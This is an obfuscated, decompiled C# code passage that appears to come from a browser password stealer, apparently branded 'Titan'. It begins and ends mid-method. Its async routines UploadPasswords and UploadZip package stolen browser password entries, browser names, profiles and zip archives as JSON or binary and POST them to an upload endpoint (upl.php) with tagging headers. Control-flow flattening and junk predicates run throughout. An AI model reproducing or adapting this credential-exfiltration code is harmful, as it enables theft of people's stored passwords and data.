			List<(string, string)> list = default(List<(string, string)>);
			TaskAwaiter<HttpResponseMessage> awaiter = default(TaskAwaiter<HttpResponseMessage>);
			bool result = default(bool);
			while (true)
			{
				switch (num2)
				{
				default:
					try
					{
						int num4 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ece50d7fbdd040d6a2ef88bc8e2c63c9 == 0)
						{
							num4 = 0;
						}
						switch (num4)
						{
						default:
							try
							{
								if (num3 != 0)
								{
									string item = (string)RFprhS3P75jy3KOq8ey(partNumber);
									int num5 = 2;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_2b2368c4632a4edc8d5c60a220a7e38a != 0)
									{
										num5 = 2;
									}
									while (true)
									{
										object obj;
										int num6;
										switch (num5)
										{
										case 3:
											obj = new List<(string, string)> { ("FM", item) };
											goto IL_01fb;
										case 2:
											if (partNumber != 1)
											{
												num6 = 3;
												goto IL_0078;
											}
											obj = new List<(string, string)>
											{
												("ai", "nfsnlksmfsTIT"),
												("bl", "Titan"),
												("FM", item)
											};
											goto IL_01fb;
										default:
											_003Cclient_003E5__2 = new HttpClient
											{
												Timeout = TimeSpan.FromMinutes(5.0)
											};
											num5 = 1;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a7ae1cef57e24e9d94d8494b0bc32582 != 0)
											{
												num5 = 0;
											}
											continue;
										case 4:
											text = (string)ADtnMX3Vj81uf4McngL(new Dictionary<string, object>
											{
												{ "data", data },
												{ "headers_info", value }
											});
											num5 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a != 0)
											{
												num5 = 0;
											}
											continue;
										case 1:
											break;
											IL_0078:
											num5 = num6;
											continue;
											IL_01fb:
											list = (List<(string, string)>)obj;
											value = new Dictionary<string, object> { { "count", list.Count } };
											num6 = 4;
											goto IL_0078;
										}
										break;
									}
								}
								try
								{
									if (num3 != 0)
									{
										int num7 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_82dddd709066400abe03a0b02fec5ef8 == 0)
										{
											num7 = 0;
										}
										switch (num7)
										{
										}
										_003Ccontent_003E5__3 = new StringContent(text, Encoding.UTF8, "application/json");
									}
									try
									{
										if (num3 == 0)
										{
											int num8 = 1;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b8f757b1bb0e439590d062ef1dfd1ea8 != 0)
											{
												num8 = 0;
											}
											switch (num8)
											{
											case 1:
												goto IL_02eb;
											}
										}
										_003Crequest_003E5__4 = new HttpRequestMessage(HttpMethod.Post, "http://localhost:8081/upl.php")
										{
											Content = (HttpContent)(object)_003Ccontent_003E5__3
										};
										goto IL_02eb;
										IL_02eb:
										try
										{
											int num9;
											if (num3 == 0)
											{
												num9 = 4;
												goto IL_0300;
											}
											goto IL_032a;
											IL_03ba:
											num3 = (_003C_003E1__state = -1);
											goto IL_0366;
											IL_0300:
											while (true)
											{
												switch (num9)
												{
												case 1:
													return;
												case 6:
													break;
												case 3:
												case 4:
													awaiter = _003C_003Eu__1;
													num9 = 2;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ece50d7fbdd040d6a2ef88bc8e2c63c9 == 0)
													{
														num9 = 0;
													}
													continue;
												case 2:
												{
													_003C_003Eu__1 = default(TaskAwaiter<HttpResponseMessage>);
													int num10 = 5;
													num9 = num10;
													continue;
												}
												case 5:
													goto IL_03ba;
												case 7:
													goto IL_03fb;
												default:
													_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
													num9 = 1;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9e71c73daa7044aaabfed909d2785f28 != 0)
													{
														num9 = 0;
													}
													continue;
												}
												break;
											}
											goto IL_032a;
											IL_03fb:
											awaiter = _003Cclient_003E5__2.SendAsync(_003Crequest_003E5__4).GetAwaiter();
											if (!awaiter.IsCompleted)
											{
												num3 = (_003C_003E1__state = 0);
												_003C_003Eu__1 = awaiter;
												num9 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0da315849de54ed684f9b65d215cef82 == 0)
												{
													num9 = 0;
												}
												goto IL_0300;
											}
											goto IL_0366;
											IL_032a:
											((HttpHeaders)_003Cclient_003E5__2.DefaultRequestHeaders).Clear();
											List<(string, string)>.Enumerator enumerator = list.GetEnumerator();
											try
											{
												while (true)
												{
													int num11;
													if (!enumerator.MoveNext())
													{
														num11 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a2037e2ddb464e04b1af571f46b721d9 != 0)
														{
															num11 = 1;
														}
													}
													else
													{
														(string, string) current = enumerator.Current;
														string item2 = current.Item1;
														string item3 = current.Item2;
														string text2 = Mdl1g9beJ(item2);
														EjtbAi3wV7U5IXZ0NZA(SA9qrM3eSLtxS2aKbsP(_003Ccontent_003E5__3), text2, item3);
														num11 = 0;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c == 0)
														{
															num11 = 0;
														}
													}
													switch (num11)
													{
													case 1:
														goto end_IL_0466;
													}
													continue;
													end_IL_0466:
													break;
												}
											}
											finally
											{
												if (num3 < 0)
												{
													int num12 = 0;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_27a6a3fb0bf64e18ad26214cc5bd5cbf == 0)
													{
														num12 = 0;
													}
													switch (num12)
													{
													default:
														((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
														break;
													}
												}
											}
											goto IL_03fb;
											IL_0366:
											result = qq86013Wl1CLMGVEg5r(awaiter.GetResult());
										}
										finally
										{
											if (num3 < 0)
											{
												int num13 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_45f5c1dbf8214b60ad014de636bf47a0 != 0)
												{
													num13 = 0;
												}
												switch (num13)
												{
												default:
													if (_003Crequest_003E5__4 != null)
													{
														((IDisposable)_003Crequest_003E5__4).Dispose();
													}
													break;
												}
											}
										}
									}
									finally
									{
										if (num3 < 0)
										{
											int num14 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fe52ee7aad7d402b973614472030210b == 0)
											{
												num14 = 0;
											}
											while (true)
											{
												switch (num14)
												{
												default:
													if (_003Ccontent_003E5__3 == null)
													{
														break;
													}
													hB4aLU3D32e5FHOeGAo(_003Ccontent_003E5__3);
													num14 = 1;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_41e44edf6ce64e0eb8cbad8566262841 != 0)
													{
														num14 = 1;
													}
													continue;
												case 1:
													break;
												}
												break;
											}
										}
									}
								}
								finally
								{
									if (num3 < 0)
									{
										int num15 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_55dbbd7190274126a63d99f48ec01573 != 0)
										{
											num15 = 0;
										}
										switch (num15)
										{
										default:
											if (_003Cclient_003E5__2 != null)
											{
												hB4aLU3D32e5FHOeGAo(_003Cclient_003E5__2);
											}
											break;
										}
									}
								}
							}
							catch
							{
								int num16 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd == 0)
								{
									num16 = 0;
								}
								result = num16 switch
								{
									_ => false, 
								};
							}
							break;
						}
					}
					catch (Exception exception)
					{
						int num17 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b384a19ad3b8411db24468d79bd4921b == 0)
						{
							num17 = 0;
						}
						switch (num17)
						{
						}
						_003C_003E1__state = -2;
						_003C_003Et__builder.SetException(exception);
						return;
					}
					goto case 2;
				case 2:
					_003C_003E1__state = -2;
					_003C_003Et__builder.SetResult(result);
					return;
				case 1:
					num3 = _003C_003E1__state;
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 == 0)
					{
						num2 = 0;
					}
					break;
				}
			}
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static object RFprhS3P75jy3KOq8ey(int P_0)
		{
			return uVg4QGFFC(P_0);
		}

		internal static object ADtnMX3Vj81uf4McngL(object P_0)
		{
			return JsonWrapper.Serialize(P_0);
		}

		internal static object SA9qrM3eSLtxS2aKbsP(object P_0)
		{
			return ((HttpContent)P_0).Headers;
		}

		internal static void EjtbAi3wV7U5IXZ0NZA(object P_0, object P_1, object P_2)
		{
			((HttpHeaders)P_0).Add((string)P_1, (string)P_2);
		}

		internal static bool qq86013Wl1CLMGVEg5r(object P_0)
		{
			return ((HttpResponseMessage)P_0).IsSuccessStatusCode;
		}

		internal static void hB4aLU3D32e5FHOeGAo(object P_0)
		{
			((IDisposable)P_0).Dispose();
		}

		internal static bool LUyXIm3q4Bc7EHpWOU0()
		{
			return bh0SqA3oYa29YHTBldo == null;
		}

		internal static object GaE2Q23kBdLioVRMcwV()
		{
			return bh0SqA3oYa29YHTBldo;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CUploadPasswords_003Ed__9 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		public List<Dictionary<string, string>> passwordEntries;

		public string browserName;

		public string profile;

		public int partNumber;

		private HttpClient _003Cclient_003E5__2;

		private StringContent _003Ccontent_003E5__3;

		private HttpRequestMessage _003Crequest_003E5__4;

		private TaskAwaiter<HttpResponseMessage> _003C_003Eu__1;

		internal static object PjTvEp3dj4lfIJip8qc;

		private void MoveNext()
		{
			//IL_02b9: Unknown result type (might be due to invalid IL or missing references)
			//IL_02c3: Expected O, but got Unknown
			//IL_0152: Unknown result type (might be due to invalid IL or missing references)
			//IL_0157: Unknown result type (might be due to invalid IL or missing references)
			//IL_0170: Expected O, but got Unknown
			//IL_032c: Unknown result type (might be due to invalid IL or missing references)
			//IL_0331: Unknown result type (might be due to invalid IL or missing references)
			//IL_033d: Expected O, but got Unknown
			//IL_0342: Expected O, but got Unknown
			int num = 2;
			int num2 = num;
			int num4 = default(int);
			string item = default(string);
			List<(string, string)> list = default(List<(string, string)>);
			Dictionary<string, object> value2 = default(Dictionary<string, object>);
			string text = default(string);
			List<(string, string)>.Enumerator enumerator = default(List<(string, string)>.Enumerator);
			TaskAwaiter<HttpResponseMessage> awaiter = default(TaskAwaiter<HttpResponseMessage>);
			bool result = default(bool);
			while (true)
			{
				switch (num2)
				{
				default:
					return;
				case 2:
					num4 = _003C_003E1__state;
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d != 0)
					{
						num2 = 1;
					}
					break;
				case 1:
					try
					{
						int num3 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d67157295db84c6c94f75787d834ce18 == 0)
						{
							num3 = 0;
						}
						switch (num3)
						{
						default:
							try
							{
								if (num4 != 0)
								{
									Dictionary<string, object> value = new Dictionary<string, object>
									{
										{ "PasswordData", passwordEntries },
										{ "BrowserName", browserName },
										{ "Profile", profile }
									};
									int num5 = 2;
									while (true)
									{
										int num6 = num5;
										while (true)
										{
											object obj;
											switch (num6)
											{
											case 2:
												item = (string)Q1ip8S3yTU4UXPPPlhu(partNumber);
												num6 = 1;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f != 0)
												{
													num6 = 0;
												}
												continue;
											default:
												goto end_IL_00db;
											case 3:
												obj = new List<(string, string)> { ("FM", item) };
												goto IL_0266;
											case 1:
												if (partNumber != 1)
												{
													num6 = 3;
													continue;
												}
												obj = new List<(string, string)>
												{
													("ai", "nfsnlksmfsTIT"),
													("bl", "Titan"),
													("FM", item)
												};
												goto IL_0266;
											case 4:
												break;
												IL_0266:
												list = (List<(string, string)>)obj;
												num6 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cc93cdf3dc534c3dab3dc33b179b0d49 == 0)
												{
													num6 = 0;
												}
												continue;
											}
											goto end_IL_00d7;
											continue;
											end_IL_00db:
											break;
										}
										value2 = new Dictionary<string, object> { { "count", list.Count } };
										num5 = 4;
										continue;
										end_IL_00d7:
										break;
									}
									text = JsonWrapper.Serialize(new Dictionary<string, object>
									{
										{ "data", value },
										{ "headers_info", value2 }
									});
									_003Cclient_003E5__2 = new HttpClient
									{
										Timeout = TimeSpan.FromMinutes(5.0)
									};
								}
								try
								{
									if (num4 != 0)
									{
										_003Ccontent_003E5__3 = new StringContent(text, (Encoding)CBAKfQ3xCj6xvaD5OgR(), "application/json");
										int num7 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1cf707a306354b369d4e8615759843cd == 0)
										{
											num7 = 0;
										}
										switch (num7)
										{
										}
									}
									try
									{
										if (num4 != 0)
										{
											HttpRequestMessage val = new HttpRequestMessage((HttpMethod)crKvFo3hjTvmWHVkx53(), "http://localhost:8081/upl.php");
											RUswSp3Fw4fsb9U6P1E((object)val, _003Ccontent_003E5__3);
											_003Crequest_003E5__4 = val;
										}
										int num8 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ec852cee07534237959d31147e6e610b == 0)
										{
											num8 = 0;
										}
										switch (num8)
										{
										default:
											try
											{
												int num9;
												if (num4 != 0)
												{
													((HttpHeaders)_003Cclient_003E5__2.DefaultRequestHeaders).Clear();
													enumerator = list.GetEnumerator();
													num9 = 1;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_670e789375a6460ea74bb17ecb5fbcdb == 0)
													{
														num9 = 1;
													}
												}
												else
												{
													awaiter = _003C_003Eu__1;
													num9 = 0;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_81c45de01cdf4248b3316a1b18e0a4cd == 0)
													{
														num9 = 0;
													}
												}
												while (true)
												{
													switch (num9)
													{
													case 5:
														return;
													case 1:
														try
														{
															while (enumerator.MoveNext())
															{
																(string, string) current = enumerator.Current;
																string item2 = current.Item1;
																string item3 = current.Item2;
																string text2 = (string)G4oKJi3bqt35wp7FK44(item2);
																int num10 = 1;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c610a6689fbb4528b41afcb43e6534ff == 0)
																{
																	num10 = 0;
																}
																while (true)
																{
																	switch (num10)
																	{
																	case 1:
																		((HttpHeaders)((HttpContent)_003Ccontent_003E5__3).Headers).Add(text2, item3);
																		num10 = 0;
																		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6d42ef378ba34dae959fbb44b007a68f != 0)
																		{
																			num10 = 0;
																		}
																		continue;
																	}
																	break;
																}
															}
														}
														finally
														{
															if (num4 < 0)
															{
																((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
																int num11 = 0;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0bc8b267bfa54292a9e9e8a4dbf325d8 == 0)
																{
																	num11 = 0;
																}
																switch (num11)
																{
																case 0:
																	break;
																}
															}
														}
														awaiter = _003Cclient_003E5__2.SendAsync(_003Crequest_003E5__4).GetAwaiter();
														num9 = 3;
														continue;
													case 4:
														result = E93feO3cUd7brJs8jIA(awaiter.GetResult());
														num9 = 6;
														continue;
													case 2:
														_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
														num9 = 5;
														continue;
													case 3:
														if (!awaiter.IsCompleted)
														{
															num4 = (_003C_003E1__state = 0);
															_003C_003Eu__1 = awaiter;
															num9 = 2;
															continue;
														}
														goto case 4;
													default:
														_003C_003Eu__1 = default(TaskAwaiter<HttpResponseMessage>);
														num4 = (_003C_003E1__state = -1);
														num9 = 4;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a849996e41fa467d89f39224cc60ea65 == 0)
														{
															num9 = 0;
														}
														continue;
													case 6:
														break;
													}
													break;
												}
											}
											finally
											{
												if (num4 < 0)
												{
													int num12 = 0;
													if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_c536c577d2dd4cb8a10bc91b372b2160 == 0)
													{
														num12 = 0;
													}
													switch (num12)
													{
													default:
														if (_003Crequest_003E5__4 != null)
														{
															iPXNmF37a9KDAesO5kZ(_003Crequest_003E5__4);
														}
														break;
													}
												}
											}
											break;
										}
									}
									finally
									{
										if (num4 < 0)
										{
											int num13 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c == 0)
											{
												num13 = 0;
											}
											switch (num13)
											{
											default:
												if (_003Ccontent_003E5__3 != null)
												{
													((IDisposable)_003Ccontent_003E5__3).Dispose();
												}
												break;
											}
										}
									}
								}
								finally
								{
									if (num4 < 0)
									{
										int num14 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8a169cd933d7455b80de4a451953602a == 0)
										{
											num14 = 0;
										}
										switch (num14)
										{
										default:
											if (_003Cclient_003E5__2 != null)
											{
												((IDisposable)_003Cclient_003E5__2).Dispose();
											}
											break;
										}
									}
								}
							}
							catch
							{
								result = false;
								int num15 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 != 0)
								{
									num15 = 0;
								}
								switch (num15)
								{
								case 0:
									break;
								}
							}
							break;
						}
					}
					catch (Exception exception)
					{
						_003C_003E1__state = -2;
						_003C_003Et__builder.SetException(exception);
						int num16 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_34d354a804a24a42981c3147e005d506 == 0)
						{
							num16 = 0;
						}
						switch (num16)
						{
						case 0:
							break;
						}
						return;
					}
					_003C_003E1__state = -2;
					_003C_003Et__builder.SetResult(result);
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6469278c15814696ac48335a22eea3f3 == 0)
					{
						num2 = 0;
					}
					break;
				case 0:
					return;
				}
			}
		}

		void IAsyncStateMachine.MoveNext()
		{
			//ILSpy generated this explicit interface implementation from .override directive in MoveNext
			this.MoveNext();
		}

		[DebuggerHidden]
		private void SetStateMachine(IAsyncStateMachine stateMachine)
		{
			_003C_003Et__builder.SetStateMachine(stateMachine);
		}

		void IAsyncStateMachine.SetStateMachine(IAsyncStateMachine stateMachine)
		{
			//ILSpy generated this explicit interface implementation from .override directive in SetStateMachine
			this.SetStateMachine(stateMachine);
		}

		internal static object Q1ip8S3yTU4UXPPPlhu(int P_0)
		{
			return uVg4QGFFC(P_0);
		}

		internal static object CBAKfQ3xCj6xvaD5OgR()
		{
			return Encoding.UTF8;
		}

		internal static object crKvFo3hjTvmWHVkx53()
		{
			return HttpMethod.Post;
		}

		internal static void RUswSp3Fw4fsb9U6P1E(object P_0, object P_1)
		{
			((HttpRequestMessage)P_0).Content = (HttpContent)P_1;
		}

		internal static object G4oKJi3bqt35wp7FK44(object P_0)
		{
			return Mdl1g9beJ((string)P_0);
		}

		internal static bool E93feO3cUd7brJs8jIA(object P_0)
		{
			return ((HttpResponseMessage)P_0).IsSuccessStatusCode;
		}

		internal static void iPXNmF37a9KDAesO5kZ(object P_0)
		{
			((IDisposable)P_0).Dispose();
		}

		internal static bool tdBYC03E78qV187rhD1()
		{
			return PjTvEp3dj4lfIJip8qc == null;
		}

		internal static object leAFmH3CcdokCA3e7Yv()
		{
			return PjTvEp3dj4lfIJip8qc;
		}
	}

	[StructLayout(LayoutKind.Auto)]
	[CompilerGenerated]
	private struct _003CUploadZip_003Ed__12 : IAsyncStateMachine
	{
		public int _003C_003E1__state;

		public AsyncTaskMethodBuilder<bool> _003C_003Et__builder;

		public byte[] zipData;

		public int partNumber;

		private HttpClient _003Cclient_003E5__2;

		private HttpRequestMessage _003Crequest_003E5__3;

		private TaskAwaiter<HttpResponseMessage> _003C_003Eu__1;

		private static object OXTovM3vUNPhFOXMKVg;

		private void MoveNext()
		{
			//IL_00dd: Unknown result type (might be due to invalid IL or missing references)
			//IL_00e2: Unknown result type (might be due to invalid IL or missing references)
			//IL_00fb: Expected O, but got Unknown
			//IL_0235: Unknown result type (might be due to invalid IL or missing references)
			//IL_023f: Expected O, but got Unknown
			//IL_0203: Unknown result type (might be due to invalid IL or missing references)
			//IL_020a: Expected O, but got Unknown
			//IL_018a: Unknown result type (might be due to invalid IL or missing references)
			//IL_018f: Unknown result type (might be due to invalid IL or missing references)
			//IL_019c: Expected O, but got Unknown
			int num = 2;
			int num2 = num;
			int num4 = default(int);
			string item3 = default(string);
			ByteArrayContent val = default(ByteArrayContent);
			TaskAwaiter<HttpResponseMessage> awaiter = default(TaskAwaiter<HttpResponseMessage>);
			List<(string, string)>.Enumerator enumerator = default(List<(string, string)>.Enumerator);
			List<(string, string)> list = default(List<(string, string)>);
			while (true)
			{
				switch (num2)
				{
				default:
					return;
				case 2:
					num4 = _003C_003E1__state;
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c0a9b4f47c443d2bfe60ead5eec5404 != 0)
					{
						num2 = 0;
					}
					break;
				case 1:
				{
					bool result;
					try
					{
						int num3 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6b3ba37cba8045438cc96cce21fb6d4b == 0)
						{
							num3 = 0;
						}
						switch (num3)
						{
						default:
							try
							{
								if (num4 != 0)
								{
									_003Cclient_003E5__2 = new HttpClient
									{
										Timeout = TimeSpan.FromMinutes(15.0)
									};
									int num5 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d5c0c5558c4d4d00a5ee55f1fa092a8f == 0)
									{
										num5 = 0;
									}
									switch (num5)
									{
									}
								}
								try
								{
									int num6;
									if (num4 != 0)
									{
										num6 = 3;
										goto IL_0136;
									}
									goto IL_01c2;
									IL_01c2:
									int num7 = 4;
									num6 = num7;
									goto IL_0136;
									IL_0136:
									while (true)
									{
										object obj;
										switch (num6)
										{
										case 1:
											if (partNumber != 1)
											{
												num6 = 0;
												if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_f557cbc46a0148bd9dea12ef9363f841 == 0)
												{
													num6 = 0;
												}
												continue;
											}
											obj = new List<(string, string)>
											{
												("ai", "nfsnlksmfsTIT"),
												("bl", "Titan"),
												("FM", item3)
											};
											goto IL_0285;
										default:
											obj = new List<(string, string)> { ("FM", item3) };
											goto IL_0285;
										case 3:
											val = new ByteArrayContent(zipData);
											num6 = 0;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 == 0)
											{
												num6 = 2;
											}
											continue;
										case 2:
											((HttpContent)val).Headers.ContentType = new MediaTypeHeaderValue("application/zip");
											item3 = (string)BLpA323aBP9h9lTeUI4(partNumber);
											num6 = 1;
											if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_95cdf70b94d54ad281e1bb9345539ee3 != 0)
											{
												num6 = 0;
											}
											continue;
										case 4:
											{
												try
												{
													int num8;
													if (num4 != 0)
													{
														num8 = 5;
														if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ec852cee07534237959d31147e6e610b == 0)
														{
															num8 = 5;
														}
													}
													else
													{
														awaiter = _003C_003Eu__1;
														_003C_003Eu__1 = default(TaskAwaiter<HttpResponseMessage>);
														num8 = 4;
													}
													while (true)
													{
														switch (num8)
														{
														case 2:
															if (!awaiter.IsCompleted)
															{
																num4 = (_003C_003E1__state = 0);
																num8 = 3;
																if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ff5c481ae87346fba6b550c5b47b2d40 != 0)
																{
																	num8 = 1;
																}
																break;
															}
															goto IL_036b;
														case 3:
															_003C_003Eu__1 = awaiter;
															num8 = 0;
															if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_93767795ab8c4dca9bcf8000910a7fcd == 0)
															{
																num8 = 0;
															}
															break;
														case 5:
															((HttpHeaders)_003Cclient_003E5__2.DefaultRequestHeaders).Clear();
															enumerator = list.GetEnumerator();
															num8 = 1;
															if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b545b0536674949bc041176e5c8d7eb == 0)
															{
																num8 = 1;
															}
															break;
														case 6:
															return;
														case 4:
															num4 = (_003C_003E1__state = -1);
															goto IL_036b;
														default:
															_003C_003Et__builder.AwaitUnsafeOnCompleted(ref awaiter, ref this);
															num8 = 6;
															break;
														case 1:
															{
																try
																{
																	while (enumerator.MoveNext())
																	{
																		(string, string) current = enumerator.Current;
																		string item = current.Item1;
																		string item2 = current.Item2;
																		int num9 = 0;
																		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ec852cee07534237959d31147e6e610b == 0)
																		{
																			num9 = 0;
																		}
																		while (true)
																		{
																			switch (num9)
																			{
																			default:
																			{
																				string text = Mdl1g9beJ(item);
																				((HttpHeaders)CaU4CG3lRcJbFbXjVWT(_003Cclient_003E5__2)).Add(text, item2);
																				num9 = 1;
																				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_82dddd709066400abe03a0b02fec5ef8 == 0)
																				{
																					num9 = 1;
																				}
																				continue;
